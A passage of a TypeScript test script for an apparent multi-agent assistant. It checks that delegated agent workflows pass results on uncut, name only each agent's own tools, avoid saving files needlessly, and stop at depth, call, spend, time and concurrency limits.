  assert(whole.summary === long && whole.data?.detail === long, "an agent's conclusions and data are not cut");
  const raw = toAgentResult({ state: "completed", text: "x".repeat(30_000) });
  assert(/6000 more characters are not shown/.test(raw.summary ?? ""), "a raw result too long to pass on says how much is missing");
}
passed.push("findings pass between agents uncut");

// ---- an agent is told only about tools it has ----
for (const agent of localSpecialists()) {
  if (agent.definition.noGoal) {
    continue;
  }
  const known = new Set(allToolOwnership().map((entry) => entry.tool));
  const prompt = await agent.prompt();
  const absent = [...new Set(prompt.match(/\b[a-z]+(?:_[a-z0-9]+)+\b/g) ?? [])].filter((name) => known.has(name) && !agent.toolNames().includes(name));
  assert(absent.length === 0, `${agent.definition.id} is told about tools it lacks: ${absent.join(", ")}`);
}
passed.push("specialist prompts name only the agent's own tools");

// ---- a file read for a task is saved only when the task needs it ----
{
  const bytes = buildSpreadsheetBuffer({ Fees: [["Item", "Amount"], ["Setup", 4200]] });
  const before = listDocuments(50).length;
  const read = JSON.parse(await readFileOnce({ bytes, fileName: "fees.xlsx", question: "What is the setup fee?" })) as { saved?: boolean; text?: string; document_id?: unknown };
  assert(/4200/.test(read.text ?? "") && read.saved === false && read.document_id === undefined, `the text comes back, with no document id (${JSON.stringify(read)})`);
  assert(listDocuments(50).length === before, "and nothing is added to his documents");
  assert(readsOnce({ delegated: true }, {}) && !readsOnce({ delegated: true }, { keep: true }) && !readsOnce({}, {}), "a step saves the file only with keep; Aadi's own read saves it as before");
  assert(readsOnce({ delegated: true, noChanges: true }, { keep: true }) && readsOnce({ noChanges: true }, {}), "and nothing is saved when he asked for no changes");
}
passed.push("attachments and Drive files are read for a task without a copy, unless the task needs one");

// ---- depth, call cap, spend, time, concurrency ----
setGoalLimitsForTests({ ...limits, maxDepth: 1 });
const deep = await delegate({
  agentId: "knowledge",
  capability: "goal",
  input: { goal: "Look up A2A." },
  depth: 2,
  grant: issueGrant({ source: "owner_chat", ownerText: "look it up", confirmation: confirmation() }),
});
assert(deep.state === "failed" && /depth/.test(deep.text ?? ""), `a nested goal is refused (${deep.state} ${deep.text})`);
passed.push("a goal deeper than the limit does not run");

mode = "cap";
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxModelCalls: 1, maxConcurrent: 1 });
const capped = await ask("Have two agents compare two things.");
assert(/used its 1 model calls/.test(capped.reply), `the shared call cap stops the job (${capped.reply.slice(0, 200)})`);
assert(capped.calls.filter(isGoal).length === 1, `only one specialist model call was allowed (${capped.calls.filter(isGoal).length})`);
passed.push("a workflow stops at its model-call cap");

mode = "budget";
setGoalLimitsForTests({ ...limits, workflowBudgetUsd: 0.001, maxConcurrent: 1 });
const costly = await ask("Have two agents compare two things.");
assert(/model budget/.test(costly.reply), `the shared spend cap stops the job (${costly.reply.slice(0, 200)})`);
passed.push("a workflow stops at its spend cap");

mode = "timeout";
setGoalLimitsForTests({ ...limits, workflowTimeoutMs: 0, maxConcurrent: 1 });
const callsBeforeTimeout = modelCalls.filter(isGoal).length;
const timed = await ask("Have two agents compare two things.");
assert(/second limit|deadline passed/.test(timed.reply), `the time limit stops the job (${timed.reply.slice(0, 200)})`);
assert(modelCalls.filter(isGoal).length === callsBeforeTimeout, "a timed-out job makes no specialist model call");
passed.push("a workflow stops at its time limit, before any specialist model call");

mode = "overlap";
overlapArrived = 0;
goalMaxInFlight = 0;
releaseOverlap = undefined;
setGoalLimitsForTests({ ...limits, maxConcurrent: 2 });
const parallelPlan = {
  title: "Side by side",
  tasks: [
    { key: "research", agent: "knowledge", capability: "goal", goal: "Look up A2A.", complexity: "light" },
    { key: "account", agent: "sales", capability: "goal", goal: "Check Acme.", complexity: "light" },
  ],
};
mode = "overlap";
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  overlapArrived += 1;
  if (overlapArrived >= 2) {
    releaseOverlap?.();
  }
  await Promise.race([
    new Promise<void>((resolve) => {
      const previous = releaseOverlap;
      releaseOverlap = () => {
        previous?.();
        resolve();
      };
      if (overlapArrived >= 2) {
        resolve();
      }
    }),
    sleep(800),
  ]);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
const overlapped = await ask("Have the agents look those two up side by side.");
assert(goalMaxInFlight >= 2, `two goal loops ran at the same time (${goalMaxInFlight})`);
assert(overlapped.reply.includes("knowledge done") && overlapped.reply.includes("sales done"), "both side-by-side goals reported back");
passed.push("two goal loops run at the same time, up to the concurrency limit");

mode = "serial";
goalInFlight = 0;
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxConcurrent: 1 });
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  await sleep(40);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
await ask("Have the agents look those two up, but only one loop at a time.");
assert(goalMaxInFlight === 1, `the concurrency limit held the second loop (${goalMaxInFlight})`);
passed.push("the concurrency limit holds a second goal loop until the first finishes");

// Shorten the production 45s wait. Hold a real model-loop call until after
// the enclosing Telegram-style scope closes, then check its dependent step and report.
async function testDeferredWorkflow(): Promise<void> {
  setGoalLimitsForTests({ enabled: true, maxConcurrent: 1 });
  const oldWait = process.env.WORKFLOW_WAIT_MS;
  process.env.WORKFLOW_WAIT_MS = "20";
  const turn = new ExecutionBudget(2_000);
  const notices: string[] = [];
  let finishLookup!: () => void;
  const hold = new Promise<void>(resolve => { finishLookup = resolve; });
  setLateNotifier(async text => {
    checkExecution();
    assert(!externalWritesOpen(), "a completion notice cannot start a domain write");
    notices.push(text);
  });
  setCompleteForTests(async params => {
    if (!isGoal(params)) {
      const last = params.messages.at(-1);
      return last?.role === "tool"
        ? priced({ text: last.content }, 0)
        : priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
    }
    if (agentOf(params) === "knowledge") {
      await hold;
      checkExecution();
      return priced({ text: RESEARCH });
    }
    assert(lastText(params).includes(RESEARCH), "the deferred dependent receives the durable lookup result");
    return priced({ text: ACCOUNT });
  });
  try {
    const foreground = await turn.run(() => ask(
      "Have the agents decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.",
    ));
    assert(foreground.reply.includes("still running") && notices.length === 0, "the foreground only announces pending work");
    turn.close();
    assert(!turn.run(externalWritesOpen), "the old Telegram continuation has lost admission");
    assert(activeJobWork().length > 0, "shutdown can see the deferred workflow and its pending notice");
    finishLookup();
    await Promise.all(activeJobWork());
    assert(notices.length === 1 && notices[0]!.includes(RESEARCH) && notices[0]!.includes(ACCOUNT),
      "a single late notice reports both completed steps after the parent closes");
    assert(notices[0]!.startsWith(`That job finished: ${PLAN.title}\n`), `it names the job by its title: ${notices[0]}`);
    passed.push("foreground wait ends, dependent workflow finishes under its own budget and reports once");
  } finally {
    turn.close();
    finishLookup();
    setLateNotifier(undefined);
    if (oldWait === undefined) delete process.env.WORKFLOW_WAIT_MS;
    else process.env.WORKFLOW_WAIT_MS = oldWait;
  }
}
await testDeferredWorkflow();

setCompleteForTests(undefined);
resetAgentModelSettings();
setToolInterceptorForTests(undefined);
setGoalLimitsForTests(undefined);
console.log(passed.map((line) => `  ok  ${line}`).join("\n"));
console.log("Goal delegation checks passed.");
process.exit(0);
